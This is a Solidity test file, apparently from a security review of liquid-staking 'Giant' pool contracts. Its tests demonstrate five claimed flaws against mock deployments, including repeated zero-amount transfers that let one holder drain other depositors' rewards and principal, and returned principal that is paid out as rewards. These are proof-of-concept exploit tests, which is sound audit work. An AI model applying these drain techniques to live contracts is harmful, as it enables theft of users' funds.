pragma solidity ^0.8.13;

// SPDX-License-Identifier: MIT

import { TestUtils } from "../utils/TestUtils.sol";
import { GiantSavETHVaultPool } from "../../contracts/liquid-staking/GiantSavETHVaultPool.sol";
import { GiantMevAndFeesPool } from "../../contracts/liquid-staking/GiantMevAndFeesPool.sol";
import { GiantLP } from "../../contracts/liquid-staking/GiantLP.sol";
import { LPToken } from "../../contracts/liquid-staking/LPToken.sol";
import { MockSavETHVault } from "../../contracts/testing/liquid-staking/MockSavETHVault.sol";

contract ReviewAGiantTest is TestUtils {

    GiantMevAndFeesPool pool;
    GiantLP glp;

    address alice = address(0xA11CE);
    address bob = address(0xB0B);
    address carol = address(0xCA201);
    address nodeRunner = address(0x1234);

    function setUp() public {
        vm.startPrank(accountFive);
        factory = createMockLSDNFactory();
        vm.stopPrank();
        manager = deployNewLiquidStakingNetwork(factory, admin, true, "LSDN");
        savETHVault = MockSavETHVault(address(manager.savETHVault()));
        pool = new GiantMevAndFeesPool(factory);
        glp = pool.lpTokenETH();
    }

    function _deposit(address u, uint256 amt) internal {
        vm.deal(u, amt);
        vm.prank(u);
        pool.depositETH{value: amt}(amt);
    }

    function _sendRewards(uint256 amt) internal {
        // Any party (syndicate payout / staking funds vault / fee recipient) sending ETH to the pool
        vm.deal(address(this), amt);
        (bool ok,) = address(pool).call{value: amt}("");
        require(ok);
    }

    /// claim A-01: burning giant MEV LP (withdrawETH / withdrawLPTokens) always reverts
    function test_A01_giantMevWithdrawETHAlwaysReverts() public {
        _deposit(alice, 1 ether);
        assertEq(pool.idleETH(), 1 ether);
        vm.warp(block.timestamp + 2 days);

        // the burn path calls beforeTokenTransfer(alice, address(0)) which distributes to recipient address(0)
        vm.prank(alice);
        vm.expectRevert(bytes("Zero address"));
        pool.withdrawETH(1 ether);

        // ETH stays locked even though it is idle and the depositor is the only LP
        assertEq(address(pool).balance, 1 ether);
        assertEq(glp.balanceOf(alice), 1 ether);
    }

    /// claim A-02: claimed[user] = due (not +=) lets a holder claim the same due again and again
    function test_A02_repeatClaimDrainsOtherLPsAndIdleETH() public {
        _deposit(alice, 1 ether);
        _deposit(bob, 1 ether);

        _sendRewards(2 ether);
        // alice triggers her claim via a zero-amount transfer (beforeTokenTransfer hook)
        vm.prank(alice);
        glp.transfer(carol, 0);
        assertEq(alice.balance, 1 ether); // fair: half of 2 ETH

        _sendRewards(2 ether);
        // fair entitlement for alice now: 2 ETH total. She keeps claiming 1 ETH per call
        for (uint256 i; i < 3; ++i) {
            vm.prank(alice);
            glp.transfer(carol, 0);
        }
        assertEq(alice.balance, 4 ether, "alice took 4 of the 4 ETH rewards (entitled to 2)");

        // one more call eats into bob's principal (idle ETH)
        vm.prank(alice);
        glp.transfer(carol, 0);
        assertEq(alice.balance, 5 ether);
        assertLt(address(pool).balance, pool.idleETH(), "pool holds less ETH than idle deposits");
    }

    /// claim A-03: a sender's claimed[] is not reset on transfer, so its future rewards are lost / claims revert
    function test_A03_senderClaimedNotResetLosesRewards() public {
        _deposit(alice, 2 ether);
        _sendRewards(2 ether);

        // alice moves half of her LP to bob (she is paid her 2 ETH accrued first)
        vm.prank(alice);
        glp.transfer(bob, 1 ether);
        assertEq(alice.balance, 2 ether);
        assertEq(pool.claimed(alice, address(glp)), 2 ether);

        // alice is now bricked: any transfer touching her reverts (underflow) until accrual catches up
        vm.prank(alice);
        vm.expectRevert();
        glp.transfer(carol, 0);

        // new rewards: 2 ETH over 2 LP -> alice entitled to 1 ETH
        _sendRewards(2 ether);
        vm.prank(alice);
        glp.transfer(carol, 0);
        assertEq(alice.balance, 2 ether, "alice received nothing of her 1 ETH share");
        vm.prank(bob);
        glp.transfer(carol, 0);
        assertEq(bob.balance, 1 ether);
        // alice's 1 ETH share is stranded in the pool
        assertEq(address(pool).balance - pool.idleETH(), 1 ether);
    }

    /// claim A-04: ETH returned by bringUnusedETHBackIntoGiantPool is not added back to idleETH and is paid out as rewards
    function test_A04_bringBackPrincipalBecomesRewards() public {
        registerSingleBLSPubKey(nodeRunner, blsPubKeyOne, accountFour);
        _deposit(alice, 4 ether);
        _deposit(bob, 4 ether);

        bytes[][] memory keys = new bytes[][](1);
        keys[0] = getBytesArrayFromBytes(blsPubKeyOne);
        uint256[][] memory amts = new uint256[][](1);
        amts[0] = getUint256ArrayFromValues(4 ether);
        address sfv = address(manager.stakingFundsVault());
        pool.batchDepositETHForStaking(getAddressArrayFromValues(sfv), getUint256ArrayFromValues(4 ether), keys, amts);
        assertEq(pool.idleETH(), 4 ether);

        vm.warp(block.timestamp + 31 minutes);
        LPToken[][] memory toks = new LPToken[][](1);
        toks[0] = new LPToken[](1);
        toks[0][0] = manager.stakingFundsVault().lpTokenForKnot(blsPubKeyOne);
        // anyone can call this
        vm.prank(carol);
        pool.bringUnusedETHBackIntoGiantPool(getAddressArrayFromValues(sfv), toks, amts);

        assertEq(address(pool).balance, 8 ether);
        assertEq(pool.idleETH(), 4 ether, "returned principal not counted as idle");
        assertEq(pool.totalRewardsReceived(), 4 ether, "principal counted as rewards");

        // no rewards were ever earned, yet alice can pull 2 ETH of principal as 'rewards'
        vm.prank(alice);
        glp.transfer(carol, 0);
        assertEq(alice.balance, 2 ether);
        // LP supply is no longer backed: 8 LP vs 4 idle ETH + 0 vault LP after alice and bob claim
        vm.prank(bob);
        glp.transfer(carol, 0);
        assertEq(address(pool).balance, 4 ether);
        assertEq(glp.totalSupply(), 8 ether);
    }

    /// claim A-05: GiantSavETHVaultPool has no receive(): bringUnusedETHBackIntoGiantPool always reverts
    function test_A05_giantSavETHPoolCannotReceiveUnusedETH() public {
        GiantSavETHVaultPool gs = new GiantSavETHVaultPool(factory);
        registerSingleBLSPubKey(nodeRunner, blsPubKeyOne, accountFour);
        vm.deal(alice, 24 ether);
        vm.prank(alice);
        gs.depositETH{value: 24 ether}(24 ether);

        bytes[][] memory keys = new bytes[][](1);
        keys[0] = getBytesArrayFromBytes(blsPubKeyOne);
        uint256[][] memory amts = new uint256[][](1);
        amts[0] = getUint256ArrayFromValues(24 ether);
        gs.batchDepositETHForStaking(getAddressArrayFromValues(address(savETHVault)), getUint256ArrayFromValues(24 ether), keys, amts);

        vm.warp(block.timestamp + 2 days);
        LPToken[][] memory toks = new LPToken[][](1);
        toks[0] = new LPToken[](1);
        toks[0][0] = savETHVault.lpTokenForKnot(blsPubKeyOne);
        vm.expectRevert(bytes("Transfer failed"));
        gs.bringUnusedETHBackIntoGiantPool(getAddressArrayFromValues(address(savETHVault)), toks, amts);
        assertEq(address(savETHVault).balance, 24 ether);
    }
}
